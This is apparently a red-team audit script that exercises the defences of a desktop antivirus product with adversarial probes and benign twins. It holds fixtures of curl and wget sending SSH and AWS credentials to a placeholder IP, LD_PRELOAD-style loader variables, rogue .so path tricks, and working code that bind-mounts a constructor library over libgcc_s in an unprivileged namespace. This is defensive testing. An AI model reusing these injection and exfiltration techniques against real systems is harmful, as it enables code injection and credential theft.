#!/usr/bin/env python3
# SPDX-License-Identifier: GPL-2.0-only
"""Independent Read-Only Red-Team Suite — Law 5 Round 5 Sign-Off Generalization Audit (Law5-R5).

Audits commit `317774e` (`research/quiet-shield-v1`) across Workstreams 1A-1E using
16 brand-new, unseen generalization probes (11 adversarial + 5 unseen benign twins,
100% benign synthetic fixtures per Law 7) across four live execution modalities:
  1. Host Python + Host Linux kernel probes (`installer.account` boundary UID matrix,
     repo-wide `<60000` UID sweep, `RC-11` honey-canary entropy, `RC-03`
     `STATE_SECRET_COMPONENT=0x103`, `RC-10` 3-manifest parity, plus live unprivileged
     `CLONE_NEWUSER | CLONE_NEWNS` bind-mount `/proc/<pid>/maps` capture for `RC-24`
     mismatched-inode and `/usr/lib/*` constructor injection)
  2. Host C11 harnesses compiled directly against live BPF/LSM sources (`sensor.bpf.c`, `self.bpf.c`)
  3. Air-gapped Linux 6.8 KVM guest execution via `vm_runner.py` (all 4 desktop `.so`
     `ctypes.CDLL` `/proc/self/maps` + `(dev, ino)` capture, tab/multi-space/nested rogue
     `.so` `/proc/self/maps` capture, full `RC-19`/`RC-13`/`RC-04`/`RC-05` cross-process
     lifecycle & RO-parent `.bashrc` healing, 6-case `AF_UNIX SOCK_SEQPACKET` `send_wall_cue_ipc`
     matrix, `RC-21`/`RC-18` CLI `--no-sysctl` & custom sysctl preservation, `RC-10` ptrace)
  4. Ephemeral offline Docker (`hearthav-lab:phase3`, `/repo:ro`, `--network none`, non-root `-u uid:gid`)
     compiled Rust tests against live `hearthd::defenses`, `hearthd::wall::Wall::apply_mesh_cue`,
     `hearth_ipc::Listener::request_verified` <-> live Python `hearth_mesh.send_wall_cue_ipc()`,
     `hearth-wall`, and `hearth-abi`

Strictly READ-ONLY on `HearthAV/` and `install-hearthav.sh`. Programmatically asserts
`0` SHA-256 overlap with ALL 336 prior items (`240` in `qs_master_corpus.json` + `32`
in `rt_law4_report.json` + `26` in `rt_law5_report.json` + `20` in `rt_law5_r3_report.json`
+ `18` in `rt_law5_r4_report.json`) and `0` internal duplicates.
"""

from __future__ import annotations

import argparse
import ctypes
import hashlib
import hmac as _hmac
import importlib.util
import json
import os
from pathlib import Path
import re
import shutil
import socket
import sqlite3
import subprocess
import sys

sys.dont_write_bytecode = True

import tempfile
import threading
import time
from types import SimpleNamespace
from typing import Any
import uuid

REPO_ROOT = Path(__file__).resolve().parents[3]
HEARTH_ROOT = REPO_ROOT / "HearthAV"
MASTER_CORPUS_PATH = REPO_ROOT / "research/quiet_shield_v1/corpus/qs_master_corpus.json"
LAW4_REPORT_PATH = Path(__file__).resolve().parent / "rt_law4_report.json"
LAW5_REPORT_PATH = Path(__file__).resolve().parent / "rt_law5_report.json"
LAW5_R3_REPORT_PATH = Path(__file__).resolve().parent / "rt_law5_r3_report.json"
LAW5_R4_REPORT_PATH = Path(__file__).resolve().parent / "rt_law5_r4_report.json"
DEFAULT_REPORT_PATH = Path(__file__).resolve().parent / "rt_law5_r5_report.json"
AUDITED_COMMIT = "317774e"

SRC_DIRS = [
    HEARTH_ROOT / "src/audit_policy",
    HEARTH_ROOT / "src/monitoring",
    HEARTH_ROOT / "src/immune",
    HEARTH_ROOT / "src/hearthshell",
    HEARTH_ROOT / "src/setup",
    HEARTH_ROOT / "src/scanning",
    HEARTH_ROOT / "src/desktop_ui",
    HEARTH_ROOT / "src/offline_rescue",
    HEARTH_ROOT / "src/unified_core",
    HEARTH_ROOT / "packaging",
]


def _add_hearth_paths() -> None:
    for d in SRC_DIRS:
        s = str(d)
        if d.is_dir() and s not in sys.path:
            sys.path.insert(0, s)


def _fnv1a64(data: bytes) -> int:
    h = 0xCBF29CE484222325
    for b in data:
        h ^= b
        h = (h * 0x0100000001B3) & 0xFFFFFFFFFFFFFFFF
    return 1 if h == 0 else h


def watch_ioc_key_v4(octets: tuple[int, int, int, int], port: int) -> int:
    """Exact mirror of `hearth_wall::watch_ioc_key` for IPv4 `(ip, port)`."""
    buf = bytes([4, *octets]) + int(port).to_bytes(2, "little")
    return _fnv1a64(buf)


# ---------------------------------------------------------------------------
# 16 Brand-New Law 5 R5 Generalization Probe Definitions + SHA-256 Proof (vs 336)
# ---------------------------------------------------------------------------
def _probe_def(
    pid: str,
    workstream: str,
    probe_type: str,
    category: str,
    kind: str,
    title: str,
    execution_env: str,
    payload: dict[str, Any],
    expected: dict[str, Any],
) -> dict[str, Any]:
    canonical = json.dumps(
        {"category": category, "kind": kind, "payload": payload, "expected": expected},
        sort_keys=True,
        separators=(",", ":"),
    )
    payload_only = json.dumps(payload, sort_keys=True, separators=(",", ":"))
    return {
        "id": pid,
        "workstream": workstream,
        "probe_type": probe_type,
        "category": category,
        "kind": kind,
        "title": title,
        "execution_env": execution_env,
        "payload": payload,
        "expected": expected,
        "sha256": hashlib.sha256(canonical.encode("utf-8")).hexdigest(),
        "payload_sha256": hashlib.sha256(payload_only.encode("utf-8")).hexdigest(),
    }


def build_probe_catalog() -> list[dict[str, Any]]:
    return [
        # --- Workstream 1A (5 probes: 4 adversarial, 1 benign twin) ---
        _probe_def(
            "L5R5-1A-01", "1A", "adversarial", "L5R5_OZCR",
            "defenses_rc24_maps_parser_whitespace_brackets_hardlink_zero_ino_traversal_mode_matrix",
            "Law 5 R5 1A (RC-24/RC-20): Compiled split_maps_fields() & maps_has_untrusted_exec_for() reject tab/multi-space/nested rogue paths (real KVM + Rust), fake [vdso]/[vsyscall] pseudo-mappings, hardlink nlink==2, zero inode==0, path traversal ../../tmp & /usr/lib/../../tmp, 0o666/0o664/symlink/(deleted), and native None mode",
            "kvm+docker_rust",
            {
                "round": "Law5-R5",
                "target_rc": "RC-24/RC-20",
                "whitespace_rogues": [
                    "libhi_core.so\tevil.so",
                    "libhi_core.so  evil.so",
                    "libhi_core.so /evil.so",
                ],
                "fake_brackets": [
                    "[vdso] /tmp/evil.so",
                    "[vsyscall] /home/alice/x.so",
                ],
                "traversals": [
                    "../../tmp/libhi_core.so",
                    "/usr/lib/../../tmp/evil.so",
                ],
                "fs_attacks": [
                    "hardlink_nlink_2",
                    "zero_inode_0",
                    "mode_0666",
                    "mode_0664",
                    "symlink",
                    "deleted_suffix",
                    "native_none_desktop_lib",
                ],
            },
            {
                "all_14_maps_tricks_rejected": True,
            },
        ),
        _probe_def(
            "L5R5-1A-02", "1A", "adversarial", "L5R5_OZCR",
            "defenses_rc24_mismatched_inode_dev_and_live_userns_bind_mount_desktop_lib_bypass",
            "Law 5 R5 1A Unseen Generalization Attack (RC-24/RC-20): Live unprivileged Linux CLONE_NEWUSER|CLONE_NEWNS mount --bind of 0o666 rogue .so (evil_ino) over 0o644 nlink=1 desktop_dir/libhi_core.so (good_ino!=evil_ino), plus direct mismatched map_inode and cross-device map_dev -> maps_has_untrusted_exec_for(&maps, Some((desktop_dir, uid, true))) MUST reject",
            "host_linux+docker_rust",
            {
                "round": "Law5-R5",
                "target_rc": "RC-24/RC-20",
                "vector": "unprivileged_userns_bind_mount_mismatched_inode_and_dev",
                "target_lib": "~/.local/share/hearthav-desktop/libhi_core.so",
                "rogue_mode": "0o666",
                "checks": ["live_host_bind_mount_maps", "docker_mismatched_inode", "docker_mismatched_dev"],
            },
            {
                "live_host_bind_mount_rejected": True,
                "mismatched_inode_rejected": True,
                "mismatched_dev_rejected": True,
            },
        ),
        _probe_def(
            "L5R5-1A-03", "1A", "adversarial", "L5R5_OZCR",
            "defenses_unprivileged_userns_bind_mount_usr_lib_constructor_and_missing_ns_user_check",
            "Law 5 R5 1A Unseen Generalization Attack (is_verified_alerts_peer): Live unprivileged Linux CLONE_NEWUSER|CLONE_NEWNS mount --bind of 0o666 rogue .so (with __attribute__((constructor))) over /usr/lib/x86_64-linux-gnu/libgcc_s.so.1 executes arbitrary constructor inside untouched root-owned /usr/bin/python3 while exe (dev,ino) matches and maps_has_untrusted_exec_for(&maps, None) accepts /usr/lib/* and is_verified_alerts_peer omits /proc/{pid}/ns/user check",
            "host_linux+docker_rust",
            {
                "round": "Law5-R5",
                "target_rc": "RC-24/RC-01",
                "vector": "unprivileged_userns_bind_mount_usr_lib_constructor_bypass",
                "target_dso": "/usr/lib/x86_64-linux-gnu/libgcc_s.so.1",
                "requires_ns_user_match": True,
            },
            {
                "usr_lib_bind_mount_rejected_or_ns_user_enforced": True,
            },
        ),
        _probe_def(
            "L5R5-1A-04", "1A", "adversarial", "L5R5_OZCR",
            "defenses_rc12_rc01_rc02_rc03_rc11_full_regressions",
            "Law 5 R5 1A Regressions (RC-12/RC-01/RC-02/RC-03/RC-11): >64KiB environ fail-closed (65548B), GCONV_PATH/GLIBC_TUNABLES/HOSTALIASES/GETCONF_DIR/LD_PRELOAD rejected, TracerPid=9876 & missing rejected, 5-component symlink walk rejected, plus RC-01/02/03/11 zero regressions",
            "host_py+docker_rust",
            {
                "round": "Law5-R5",
                "target_rc": "RC-12/RC-01/RC-02/RC-03/RC-11",
                "environ_bytes": 65548,
                "env_vars": [
                    "GCONV_PATH=/tmp/r5_gc",
                    "GLIBC_TUNABLES=glibc.malloc.mxfast=0",
                    "HOSTALIASES=/tmp/r5_hosts",
                    "GETCONF_DIR=/tmp/r5_gcdir",
                    "LD_PRELOAD=/tmp/r5_ld.so",
                ],
                "tracer_pid": 9876,
                "symlinks": ["home", ".local", "share", "hearthav-desktop", ".desktop-install"],
            },
            {
                "rc12_all_ok": True,
                "rc01_02_03_11_all_ok": True,
            },
        ),
        _probe_def(
            "L5R5-1A-05", "1A", "benign_twin", "L5R5_OZCR",
            "defenses_desktop_4_native_libs_real_dlopen_matching_ino_and_native_libffi_trampoline",
            "Law 5 R5 1A Unseen Benign Twin (RC-24/RC-20): All 4 real regular 0o644 nlink=1 HearthAV desktop native .so libs loaded live in KVM (exact dev/ino verified) AND via live libc::dlopen in Docker Rust /proc/self/maps accepted by maps_has_untrusted_exec_for(&maps, Some((desktop_dir, uid, true))), plus /usr/bin/hearth-ctl + libc.so.6 + [vdso] + anonymous r-xp libffi trampoline under desktop_dir=None accepted",
            "kvm+docker_rust",
            {
                "round": "Law5-R5",
                "target_rc": "RC-24/RC-20",
                "twin": "r5_all_4_desktop_libs_live_dlopen_and_native_libffi_trampoline",
                "libs": ["libhi_core.so", "libhs_lex_core.so", "libhs_confinement.so", "libhs_atlas.so"],
                "native_entries": ["/usr/bin/hearth-ctl", "libc.so.6", "[vdso]", "anonymous_r_xp_libffi"],
            },
            {
                "kvm_all_4_loaded_and_ino_matched": True,
                "docker_live_dlopen_all_4_accepted": True,
                "native_none_with_libffi_accepted": True,
            },
        ),

        # --- Workstream 1B (2 probes: 1 adversarial, 1 benign twin) ---
        _probe_def(
            "L5R5-1B-01", "1B", "adversarial", "L5R5_KSIR",
            "immune_rc19_rc13_rc04_rc05_full_kvm_lifecycle_restart_dup_and_ro_parent_rejections",
            "Law 5 R5 1B (RC-19/RC-13/RC-04/RC-05): Live KVM eng1->eng2 cross-process thaw sync ONCE + eng2/eng3 replay blocked + unsynced in-process restart-duplicate seq=k->seq=k+1 blocked + tamper fp/lineage/wrong_boot_id/unauth containment rejected + 3610s/-15s TTL & undo auth/0-strike & non-cgroup peer rejected + 0555 RO-parent symlink/hardlink/foreign-UID/TOCTOU rejected",
            "kvm",
            {
                "round": "Law5-R5",
                "target_rc": "RC-19/RC-13/RC-04/RC-05",
                "incident_id": "inc-r5-1",
                "restart_dup_incident": "inc-r5-2",
                "lineage_id": "lin-r5-alpha",
                "tamper_lineage_id": "lin-r5-spoof",
                "wrong_boot_id": "22222222-3333-4444-8555-666666666666",
                "bad_ttls_s": [3610, -15],
            },
            {
                "cross_proc_and_replay_ok": True,
                "restart_dup_blocked": True,
                "rc04_ok": True,
                "rc05_ok": True,
            },
        ),
        _probe_def(
            "L5R5-1B-02", "1B", "benign_twin", "L5R5_KSIR",
            "immune_benign_cross_proc_thaw_sync_undo_and_ro_bashrc_heal",
            "Law 5 R5 1B Unseen Benign Twin (RC-19/RC-05): Live KVM legitimate eng1->eng2 thaw sync (unfrozen + callback), authenticated undo restoring autostart file, and 0555 RO-parent .bashrc clean healing",
            "kvm",
            {
                "round": "Law5-R5",
                "twin": "r5_cross_proc_thaw_sync_undo_ro_bashrc",
                "incident_id": "inc-r5-twin-1b",
                "rc_target": ".bashrc",
            },
            {
                "cross_proc_sync_ok": True,
                "auth_undo_ok": True,
                "ro_bashrc_healed": True,
            },
        ),

        # --- Workstream 1C (4 probes: 3 adversarial, 1 benign twin) ---
        _probe_def(
            "L5R5-1C-01", "1C", "adversarial", "L5R5_MWER",
            "mesh_wall_cue_ipc_rc23_live_rust_listener_request_verified_econnreset_returns_false",
            "Law 5 R5 1C (RC-23/RC-22): Live compiled Rust hearth_ipc::Listener::request_verified(|| Some(uid), defenses::is_verified_alerts_peer) rejects unverified live Python hearth_mesh.send_wall_cue_ipc() peer by dropping fd without recv() (ECONNRESET) -> send_wall_cue_ipc() MUST return False",
            "docker_rust",
            {
                "round": "Law5-R5",
                "target_rc": "RC-23/RC-22",
                "vector": "live_rust_request_verified_drop_without_recv_econnreset",
                "target_pid": 8842,
                "lineage_token": 0xCAFE55,
            },
            {
                "rejected_by_rust": True,
                "py_returned_false": True,
            },
        ),
        _probe_def(
            "L5R5-1C-02", "1C", "adversarial", "L5R5_MWER",
            "mesh_wall_cue_ipc_rc23_rc14_kvm_6_case_server_matrix_and_rust_wall_4_of_4",
            "Law 5 R5 1C (RC-23/RC-22/RC-14/RC-06): Live KVM AF_UNIX SOCK_SEQPACKET 6-case server matrix (close-without-recv ECONNRESET->False, post-recv EOF b''->False, b'rejected'->False, slow stall 300ms >250ms->False, trailing-garbage b'ok-extra'->False, clean b'ok'->True) + compiled Rust Wall::apply_mesh_cue() accepts & triggers 4/4 wire frames including string '198.51.100.88:443' and numeric target_peer",
            "kvm+docker_rust",
            {
                "round": "Law5-R5",
                "target_rc": "RC-23/RC-22/RC-14/RC-06",
                "scrutiny_pid": 7310,
                "scrutiny_lineage": 0xD00D01,
                "hold_pid": 7311,
                "hold_lineage": 0xD00D02,
                "numeric_ioc_ip": "203.0.113.44",
                "numeric_ioc_port": 8443,
                "string_ioc": "198.51.100.88:443",
                "server_matrix": [
                    "close_without_recv_econnreset",
                    "post_recv_eof_empty",
                    "rejected",
                    "slow_stall_300ms",
                    "trailing_garbage_ok_extra",
                    "clean_ok",
                ],
            },
            {
                "all_5_negative_cases_false": True,
                "all_4_clean_ok_true": True,
                "rust_4_of_4_enforced": True,
            },
        ),
        _probe_def(
            "L5R5-1C-03", "1C", "adversarial", "L5R5_MWER",
            "wall_rc15_rc06_curl_wget_cred_exfil_3m_10m_regression",
            "Law 5 R5 1C Regression (RC-15/RC-06): Compiled Rust hearth-wall Autonomous — verified /usr/bin/curl & /usr/bin/wget reading credentials + 3 MiB & 10 MiB HTTPS:443 exfil to 203.0.113.55 hit Some(Sever) (4/4), and upstream backup exclusion test passes",
            "docker_rust",
            {
                "round": "Law5-R5",
                "target_rc": "RC-15/RC-06",
                "cases": [
                    {"bin": "/usr/bin/curl", "cred": "~/.ssh/id_ed25519", "mib": 3.0},
                    {"bin": "/usr/bin/curl", "cred": "~/.aws/credentials", "mib": 10.0},
                    {"bin": "/usr/bin/wget", "cred": "~/.ssh/id_ed25519", "mib": 3.0},
                    {"bin": "/usr/bin/wget", "cred": "~/.aws/credentials", "mib": 10.0},
                ],
                "dst_ip": "203.0.113.55",
                "dst_port": 443,
            },
            {
                "all_4_sever": True,
                "upstream_backup_test_passes": True,
            },
        ),
        _probe_def(
            "L5R5-1C-04", "1C", "benign_twin", "L5R5_MWER",
            "wall_rc15_benign_curl_wget_other_and_6_apps_zero_fp",
            "Law 5 R5 1C Unseen Benign Twin (RC-15/RC-06): Compiled Rust hearth-wall Autonomous — benign non-cred 4 MiB curl/wget uploads -> None/None, plus rsync/firefox/ssh/openvpn/cargo/git -> 6/6 None (0 FP across all 8 benign apps)",
            "docker_rust",
            {
                "round": "Law5-R5",
                "twin": "r5_benign_curl_wget_4m_other_plus_6_apps",
                "binaries": [
                    "/usr/bin/curl",
                    "/usr/bin/wget",
                    "/usr/bin/rsync",
                    "/usr/lib/firefox/firefox",
                    "/usr/bin/ssh",
                    "/usr/sbin/openvpn",
                    "/usr/bin/cargo",
                    "/usr/bin/git",
                ],
                "upload_bytes": 4194304,
            },
            {
                "zero_false_positives_8_of_8": True,
            },
        ),

        # --- Workstream 1D (3 probes: 2 adversarial, 1 benign twin) ---
        _probe_def(
            "L5R5-1D-01", "1D", "adversarial", "L5R5_TKCR",
            "uid_boundary_60000_65533_full_stack_r5_regression",
            "Law 5 R5 1D Regression (RC-16/RC-07): installer.account(), guard.CORE_UID, and Rust ABI->Wall->Responses accept 6/6 [60000,60001,61000,62222,65500,65533] & reject 4/4 [0,999,65534,65535]; 0 residual <60000 UID checks",
            "host_py+docker_rust",
            {
                "round": "Law5-R5",
                "target_rc": "RC-16/RC-07",
                "accept_uids": [60000, 60001, 61000, 62222, 65500, 65533],
                "reject_uids": [0, 999, 65534, 65535],
            },
            {
                "installer_6_and_4": True,
                "guard_6_and_4": True,
                "rust_6_and_4": True,
                "zero_residual_lt_60000": True,
            },
        ),
        _probe_def(
            "L5R5-1D-02", "1D", "adversarial", "L5R5_TKCR",
            "uid_storm_attackers_c11_sensor_self_bpf_and_covert_af_r5_regressions",
            "Law 5 R5 1D Regressions (RC-17/RC-08/RC-09): Under 12-eq & 90-rot UidStorm(1000), self.loss==false and /tmp/r5_storm_exfil + python3 + cred-curl hit Some(Sever) (6/6); live Host C11 real 3-arg sensor.bpf.c & self.bpf.c + Rust covert AF_PACKET/AF_VSOCK/AF_XDP proto==0 (3/3) hold",
            "host_c11+docker_rust",
            {
                "round": "Law5-R5",
                "target_rc": "RC-17/RC-08/RC-09",
                "storms": [12, 90],
                "attackers": ["/tmp/r5_storm_exfil", "/usr/bin/python3", "/usr/bin/curl+cred"],
                "dst_ip": "203.0.113.105",
            },
            {
                "storm_attackers_sever_loss_false": True,
                "sensor_and_self_c11_ok": True,
                "covert_af_3_of_3": True,
            },
        ),
        _probe_def(
            "L5R5-1D-03", "1D", "benign_twin", "L5R5_TKCR",
            "uid_storm_6_benign_twins_zero_collateral_r5",
            "Law 5 R5 1D Unseen Benign Twin (RC-17): Under 12-eq & 90-rot UidStorm(1000), rsync, borg, thunderbird, git, firefox, and ssh ALL get None (0/12 collateral alerts)",
            "docker_rust",
            {
                "round": "Law5-R5",
                "twin": "r5_six_benign_apps_under_uid_storm_12_90",
                "apps": [
                    "/usr/bin/rsync",
                    "/usr/bin/borg",
                    "/usr/bin/thunderbird",
                    "/usr/bin/git",
                    "/usr/lib/firefox/firefox",
                    "/usr/bin/ssh",
                ],
                "storms": [12, 90],
            },
            {
                "collateral_severs": 0,
            },
        ),

        # --- Workstream 1E (2 probes: 1 adversarial, 1 benign twin) ---
        _probe_def(
            "L5R5-1E-01", "1E", "adversarial", "L5R5_QSDP",
            "setup_desktop_cli_no_sysctl_and_custom_sysctl_preservation_r5_kvm",
            "Law 5 R5 1E (RC-21/RC-18): Live KVM setup_desktop.py --quiet-shield --no-sysctl --check parses cleanly, --help documents --no-sysctl, apply_quiet_shield_args & admin_core thread quiet_shield_sysctl faithfully; custom non-managed sysctl preserved across setup_core install/remove & install-hearthav.sh --no-sysctl guard; managed & legacy Phase-1 handled; symlink/hardlink rejected",
            "kvm",
            {
                "round": "Law5-R5",
                "target_rc": "RC-21/RC-18",
                "cli_args": ["--quiet-shield", "--no-sysctl", "--check"],
                "custom_header": "# Site admin sysctl policy R5 — preserve verbatim",
            },
            {
                "rc21_cli_and_plan_ok": True,
                "rc18_custom_preserved_and_links_rejected": True,
            },
        ),
        _probe_def(
            "L5R5-1E-02", "1E", "benign_twin", "L5R5_QSDP",
            "quiet_shield_kvm_ptrace_balanced_upgrade_and_3_manifest_parity_r5",
            "Law 5 R5 1E Unseen Benign Twin (RC-10/RC-21): Live KVM unprivileged parent-child ptrace(PTRACE_ATTACH) rc=0 under yama.ptrace_scope=1, userns_safe=True, fresh Balanced & upgrade opt-out preservation, and 3-manifest sysctl byte parity",
            "host_py+kvm",
            {
                "round": "Law5-R5",
                "twin": "r5_ptrace_balanced_optouts_3_manifests",
                "expected_ptrace_rc": 0,
            },
            {
                "ptrace_rc_0": True,
                "fresh_and_upgrade_ok": True,
                "all_3_manifests_match": True,
            },
        ),
    ]


def verify_zero_sha256_overlap_336(probes: list[dict[str, Any]]) -> tuple[int, int]:
    """Fail loudly if ANY Law 5 R5 probe overlaps ALL 336 prior items (240+32+26+20+18) or duplicates internally."""
    master_data = json.loads(MASTER_CORPUS_PATH.read_text(encoding="utf-8"))
    master_items = master_data["items"] if isinstance(master_data, dict) else master_data
    law4_items = json.loads(LAW4_REPORT_PATH.read_text(encoding="utf-8"))["probes"]
    law5_items = json.loads(LAW5_REPORT_PATH.read_text(encoding="utf-8"))["probes"]
    law5_r3_items = json.loads(LAW5_R3_REPORT_PATH.read_text(encoding="utf-8"))["probes"]
    law5_r4_items = json.loads(LAW5_R4_REPORT_PATH.read_text(encoding="utf-8"))["probes"]

    all_prior = (
        list(master_items)
        + list(law4_items)
        + list(law5_items)
        + list(law5_r3_items)
        + list(law5_r4_items)
    )
    prior_total = len(all_prior)
    if prior_total != 336:
        raise RuntimeError(f"Expected 336 prior items (240+32+26+20+18), got {prior_total}")

    prior_hashes: set[str] = set()
    for it in all_prior:
        if "sha256" in it:
            prior_hashes.add(str(it["sha256"]).lower())
        if "payload_sha256" in it:
            prior_hashes.add(str(it["payload_sha256"]).lower())
        p_raw = json.dumps(it.get("payload", {}), sort_keys=True, separators=(",", ":"))
        prior_hashes.add(hashlib.sha256(p_raw.encode("utf-8")).hexdigest().lower())

    seen_full: set[str] = set()
    seen_payload: set[str] = set()
    overlap = 0
    for p in probes:
        h1 = p["sha256"].lower()
        h2 = p["payload_sha256"].lower()
        if h1 in prior_hashes or h2 in prior_hashes:
            overlap += 1
        if h1 in seen_full or h2 in seen_payload:
            raise RuntimeError(f"Internal duplicate Law 5 R5 probe hash for {p['id']}")
        seen_full.add(h1)
        seen_payload.add(h2)
    if overlap > 0:
        raise RuntimeError(f"FATAL: {overlap} SHA-256 overlap(s) with prior 336 items!")
    return overlap, prior_total


# ---------------------------------------------------------------------------
# Modality 1: Host Python + Host Linux Kernel Probes
# ---------------------------------------------------------------------------
def run_host_linux_userns_bind_mount_probes() -> dict[str, Any]:
    """Capture LIVE Linux kernel `/proc/<pid>/maps` under unprivileged CLONE_NEWUSER|CLONE_NEWNS bind-mounts."""
    res: dict[str, Any] = {}

    # 1. Live unprivileged bind-mount of 0o666 rogue .so over 0o644 nlink=1 desktop_dir/libhi_core.so (RC-25)
    with tempfile.TemporaryDirectory(prefix="l5r5_userns_desk_") as td:
        td_path = Path(td)
        desk = td_path / ".local" / "share" / "hearthav-desktop"
        desk.mkdir(parents=True)
        good = desk / "libhi_core.so"
        evil = td_path / "rogue_0666.so"
        shutil.copy2(HEARTH_ROOT / "prebuilt/libhi_core.so", good)
        shutil.copy2(HEARTH_ROOT / "prebuilt/libhs_atlas.so", evil)
        os.chmod(good, 0o644)
        os.chmod(evil, 0o666)
        good_st = os.lstat(good)
        evil_st = os.lstat(evil)

        child_code = f"""
import ctypes, os, sys, time
libc = ctypes.CDLL("libc.so.6", use_errno=True)
uid, gid = os.getuid(), os.getgid()
if libc.unshare(0x10000000 | 0x00020000) != 0:
    print("ERR_UNSHARE", ctypes.get_errno(), flush=True); sys.exit(2)
open("/proc/self/setgroups", "w").write("deny")
open("/proc/self/uid_map", "w").write(f"0 {{uid}} 1\\n")
open("/proc/self/gid_map", "w").write(f"0 {{gid}} 1\\n")
if libc.mount(b"{evil}", b"{good}", None, 4096, None) != 0:
    print("ERR_MOUNT", ctypes.get_errno(), flush=True); sys.exit(3)
_h = ctypes.CDLL("{good}")
print("READY", flush=True)
time.sleep(10)
"""
        p = subprocess.Popen(
            [sys.executable, "-B", "-c", child_code],
            stdout=subprocess.PIPE,
            stderr=subprocess.PIPE,
            text=True,
        )
        try:
            assert p.stdout is not None
            first = p.stdout.readline().strip()
            if first != "READY":
                err = p.stderr.read() if p.stderr else ""
                raise RuntimeError(f"Host userns desktop bind-mount failed: {first!r} {err!r}")
            maps = Path(f"/proc/{p.pid}/maps").read_text(encoding="utf-8", errors="ignore")
            rx_lines = [
                ln.replace(str(desk), "__DESKTOP_DIR__")
                for ln in maps.splitlines()
                if str(good) in ln and len(ln.split()) >= 6 and "x" in ln.split()[1]
            ]
            parent_user_ns = os.readlink("/proc/self/ns/user")
            child_user_ns = os.readlink(f"/proc/{p.pid}/ns/user")
            res["desktop_bind"] = {
                "good_ino": int(good_st.st_ino),
                "evil_ino": int(evil_st.st_ino),
                "rx_lines": rx_lines,
                "contains_deleted": any("(deleted)" in ln for ln in rx_lines),
                "parent_user_ns": parent_user_ns,
                "child_user_ns": child_user_ns,
                "user_ns_differs": parent_user_ns != child_user_ns,
            }
        finally:
            p.kill()
            p.wait(timeout=5)

    # 2. Live unprivileged bind-mount of 0o666 benign-constructor .so over /usr/lib/x86_64-linux-gnu/libgcc_s.so.1 (RC-26)
    target_dso = "/usr/lib/x86_64-linux-gnu/libgcc_s.so.1"
    if not Path(target_dso).exists():
        target_dso = "/lib/x86_64-linux-gnu/libgcc_s.so.1"
    host_dso_st = os.stat(target_dso)
    with tempfile.TemporaryDirectory(prefix="l5r5_userns_usrlib_") as td:
        td_path = Path(td)
        c_src = td_path / "benign_ctor.c"
        ctor_so = td_path / "benign_ctor.so"
        c_src.write_text(
            '#include <stdio.h>\n'
            '#include <unistd.h>\n'
            '__attribute__((constructor)) static void r5_ctor(void) {\n'
            '    fprintf(stdout, "R5_CTOR_PID=%d\\n", getpid());\n'
            '    fflush(stdout);\n'
            '}\n',
            encoding="utf-8",
        )
        subprocess.run(["/usr/bin/cc", "-shared", "-fPIC", str(c_src), "-o", str(ctor_so)], check=True)
        os.chmod(ctor_so, 0o666)
        ctor_st = os.lstat(ctor_so)
        child_code2 = f"""
import ctypes, os, sys, time
libc = ctypes.CDLL("libc.so.6", use_errno=True)
uid, gid = os.getuid(), os.getgid()
if libc.unshare(0x10000000 | 0x00020000) != 0:
    print("ERR_UNSHARE", ctypes.get_errno(), flush=True); sys.exit(2)
open("/proc/self/setgroups", "w").write("deny")
open("/proc/self/uid_map", "w").write(f"0 {{uid}} 1\\n")
open("/proc/self/gid_map", "w").write(f"0 {{gid}} 1\\n")
if libc.mount(b"{ctor_so}", b"{target_dso}", None, 4096, None) != 0:
    print("ERR_MOUNT", ctypes.get_errno(), flush=True); sys.exit(3)
_h = ctypes.CDLL("{target_dso}")
print("READY_USRLIB", flush=True)
time.sleep(10)
"""
        p2 = subprocess.Popen(
            [sys.executable, "-B", "-c", child_code2],
            stdout=subprocess.PIPE,
            stderr=subprocess.PIPE,
            text=True,
        )
        try:
            assert p2.stdout is not None
            l1 = p2.stdout.readline().strip()
            l2 = p2.stdout.readline().strip()
            if not (l1.startswith("R5_CTOR_PID=") and l2 == "READY_USRLIB"):
                err = p2.stderr.read() if p2.stderr else ""
                raise RuntimeError(f"Host userns /usr/lib bind-mount failed: {l1!r} {l2!r} {err!r}")
            exe_link = os.readlink(f"/proc/{p2.pid}/exe")
            proc_exe_st = os.stat(f"/proc/{p2.pid}/exe")
            host_exe_st = os.stat(exe_link)
            maps2 = Path(f"/proc/{p2.pid}/maps").read_text(encoding="utf-8", errors="ignore")
            rx2 = [
                ln for ln in maps2.splitlines()
                if Path(target_dso).name in ln and len(ln.split()) >= 6 and "x" in ln.split()[1]
            ]
            p_uns = os.readlink("/proc/self/ns/user")
            c_uns = os.readlink(f"/proc/{p2.pid}/ns/user")
            res["usrlib_bind"] = {
                "target_dso": target_dso,
                "ctor_ran": l1 == f"R5_CTOR_PID={p2.pid}",
                "ctor_line": l1,
                "exe_link": exe_link,
                "exe_dev_ino_match": (
                    proc_exe_st.st_dev == host_exe_st.st_dev
                    and proc_exe_st.st_ino == host_exe_st.st_ino
                ),
                "host_dso_ino": int(host_dso_st.st_ino),
                "ctor_so_ino": int(ctor_st.st_ino),
                "rx_lines": rx2,
                "parent_user_ns": p_uns,
                "child_user_ns": c_uns,
                "user_ns_differs": p_uns != c_uns,
            }
        finally:
            p2.kill()
            p2.wait(timeout=5)

    # Check whether defenses.rs enforces /proc/{pid}/ns/user equality
    defenses_src = (HEARTH_ROOT / "core/bins/hearthd/src/defenses.rs").read_text(encoding="utf-8")
    res["defenses_checks_ns_user"] = "ns/user" in defenses_src
    return res


def run_host_python_probes() -> dict[str, Any]:
    _add_hearth_paths()
    shared: dict[str, Any] = {}

    import guard
    import installer

    accept_uids = [60000, 60001, 61000, 62222, 65500, 65533]
    reject_uids = [0, 999, 65534, 65535]

    def _inst_ok(u: int) -> bool:
        try:
            installer.account(SimpleNamespace(pw_name="homedr5", pw_uid=u, pw_dir="/home/homedr5"))
            return True
        except ValueError:
            return False

    inst_acc = [_inst_ok(u) for u in accept_uids]
    inst_rej = [not _inst_ok(u) for u in reject_uids]
    guard_acc = [bool(guard.CORE_UID.fullmatch(str(u))) for u in accept_uids]
    guard_rej = [not bool(guard.CORE_UID.fullmatch(str(u))) for u in reject_uids]

    uid_lt_60k_re = re.compile(
        r"(?:pw_uid|uid|UID)\s*(?:<\s*60000|<=\s*59999|in\s*range\(\s*1000\s*,\s*60000\s*\)|1000\s*-\s*59999|1000\.\.=59999)"
    )
    residual_hits: list[str] = []
    code_exts = {".py", ".rs", ".c", ".h", ".sh"}
    for sub in ("src", "packaging", "confinement", "core"):
        root = HEARTH_ROOT / sub
        for fp in root.rglob("*"):
            if not fp.is_file() or fp.suffix not in code_exts:
                continue
